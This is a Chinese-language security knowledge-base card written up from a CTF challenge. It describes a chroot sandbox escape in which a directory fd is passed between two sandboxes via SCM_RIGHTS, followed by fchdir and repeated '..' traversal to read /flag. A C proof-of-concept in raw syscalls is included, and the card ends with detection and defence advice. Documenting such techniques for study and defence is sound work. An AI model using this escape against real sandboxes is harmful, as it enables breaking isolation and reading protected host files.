---
id: binary-pwn-sandbox-escape-scm-rights-cwd-fd-chroot-escape
title: chroot 沙箱未重新挂载根：unix socket SCM_RIGHTS 把工作目录 fd 传给另一沙箱，接收方 fchdir 后连续 .. 穿越到真实根读 flag
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: scm-rights-fd-passing-chroot-escape
tags:
- linux
- sandbox-escape
- chroot
- scm-rights
- unix-socket
- namespace
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1067
  verified_at: '2026-12-11T16:09:47+08:00'
  notes: 已对照原文 Pwn/broken_simulator 0x05 核对：双沙箱 send/recv、SCM_RIGHTS 传 open(.) fd、fchdir+连续 chdir(..) 8 次穿越、open flag 读取与原文 send.c/recv.c 一致；与既有 chroot-cwd-double-chroot-fd-escape 卡为 related（该卡覆盖同进程已打开 fd 逃逸，本卡为跨沙箱 SCM_RIGHTS 获取 fd 的场景），dedup verdict=related，保留并列。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-scm-rights-cwd-fd-chroot-escape/
draft: false
kb_aliases:
- SCM_RIGHTS chroot 逃逸
- sendmsg 传 fd 跨 chroot
- fchdir 父目录穿越
- chroot 未 pivot_root
---

## 一句话结论

题目同时运行多个 chroot 沙箱实例（每次选取不同根目录 box0~box3），但只用 chroot+namespace 隔离、**没有重新挂载根**：沙箱 A 通过 unix socket 用 `SCM_RIGHTS` 把自己当前目录（`open(".")`）的 fd 传给沙箱 B；B 收到 fd 后 `fchdir(fd)`，再连续 `chdir("..")`——fd 指向的 dentry 其父链仍在真实根下，与 B 的 chroot 根永远不会相交，于是一路穿越到宿主真实根目录，打开 `/flag` 读出。

## 原理

- **chroot 的边界是进程视角**：chroot 只改变进程的根目录指针；已打开 fd 指向的 dentry 不受影响，其父目录链仍通到文件系统真实根。若沙箱没有 `pivot_root`/`chroot(".")` 后重新挂载，宿主路径依然可达。
- **SCM_RIGHTS 跨进程传 fd**：unix socket 的 `sendmsg` 可携带 `SCM_RIGHTS` 控制消息，把发送进程的 fd 复制到接收进程；权限检查只针对发送时，接收方以自己的权限使用该 fd。
- **两沙箱配合**：发送侧（沙箱 A，被允许访问自己的 cwd）`open(".", O_RDONLY)` 得到目录 fd 发送；接收侧（沙箱 B）`recvmsg` 取 fd、`fchdir` 进入该目录，再循环 `chdir("..")` 上升。由于 A 的目录在真实根下有自己的父链，B 借助 A 的 dentry 摆脱自己的 chroot。
- **为什么成立**：出题人假设“单沙箱无法越狱”，但同题多实例共享宿主 unix socket 路径且未做 mount namespace 隔离时，fd 传递就把另一个沙箱的真实路径借了过来。文章强调“接收 fd 的父目录永远不会和当前 chroot 相等，所以能一直穿越”。
- **适用面**：任何以 chroot 为唯一隔离、允许进程间传 fd（unix socket、pidfd_getfd 等）、且沙箱间可通信的环境。

## 触发条件

- 沙箱隔离只用 chroot + PID/mount namespace（mount namespace 未隐藏宿主根，或未 pivot_root 重建）。
- 攻击者可在两个沙箱实例中各执行代码（如本题同时开两个进程分别跑 send/recv）。
- 存在可相互连接的 unix socket 路径（同一 mount namespace 可见）。
- 接收侧有读 `/flag` 的权限（root 或文件可读）。

## 利用步骤

1. 编写 send 端（沙箱 A）：`socket(AF_UNIX, SOCK_STREAM)` 连到约定路径；`open(".", O_RDONLY)` 取 cwd fd；`sendmsg` 通过 `SCM_RIGHTS` 发送该 fd；屏蔽 SIGALRM 防沙箱计时打断。
2. 编写 recv 端（沙箱 B）：`bind/listen/accept` 同路径；`recvmsg` 收取 fd；`fchdir(fd)`；循环 `chdir("..")` 若干次（如 8 次）直到真实根。
3. `open("flag")`→`read`→`write(1)` 输出。两端均用裸 syscall 实现（无 libc 环境）。

## PoC

```c
// send.c 关键：SCM_RIGHTS 传 cwd fd
int send_fd(int socket, int fd) {
    struct msghdr msg = {0}; char buffer[1] = {0};
    char cmsg_buffer[CMSG_SPACE(sizeof(int))];
    msg.msg_control = cmsg_buffer; msg.msg_controllen = sizeof(cmsg_buffer);
    struct cmsghdr *cmsg = CMSG_FIRSTHDR(&msg);
    cmsg->cmsg_level = SOL_SOCKET; cmsg->cmsg_type = SCM_RIGHTS;
    cmsg->cmsg_len = CMSG_LEN(sizeof(int));
    __builtin_memcpy(CMSG_DATA(cmsg), &fd, sizeof(fd));
    struct iovec iov = {buffer, sizeof(buffer)};
    msg.msg_iov = &iov; msg.msg_iovlen = 1;
    syscall3(SYS_sendmsg, socket, (long)&msg, 0);
}
int cwd_fd = syscall2(SYS_open, (long)".", O_RDONLY);
send_fd(client_socket, cwd_fd);

// recv.c 关键：fchdir + 连续 ..
int received_fd = recv_fd(client_socket);
syscall1(SYS_fchdir, received_fd);
for (int i = 0; i < 8; ++i) syscall1(SYS_chdir, (long)"..");
int ffd = syscall2(SYS_open, (long)"flag", 0);
syscall3(SYS_read, ffd, (long)buf, 64);
syscall3(SYS_write, 1, (long)buf, 64);
```

## 变体与关联

- 变体：`pidfd_getfd` 从同 namespace 的其它进程复制 fd；`/proc/<pid>/root` 访问（若允许）。
- 变体：若沙箱重新挂载了根但未 `pivot_root`，旧根的引用仍可能通过 open fd/挂载点残留到达。
- 关联：容器逃逸中“挂载传播/挂载点泄漏”类手法同一逻辑层。
- 边界：原文为 CTF（confidence medium），依赖两个沙箱实例可通信；单沙箱部署下不成立。

## 检测与防御

- 使用 `pivot_root` 并 `umount` 旧根（或 unshare mount namespace 后重新挂载 `tmpfs` 为根），使 fd 父链不出隔离树。
- 沙箱间禁止 unix socket/fd 传递（seccomp 拦 `sendmsg/recvmsg` 的 SCM_RIGHTS、`pidfd_getfd`）；socket 路径隔离在各自 mount namespace。
- 检测：跨沙箱 socket 上的 SCM_RIGHTS 消息；沙箱进程 `fchdir` 后连续 `..` 的路径行为。
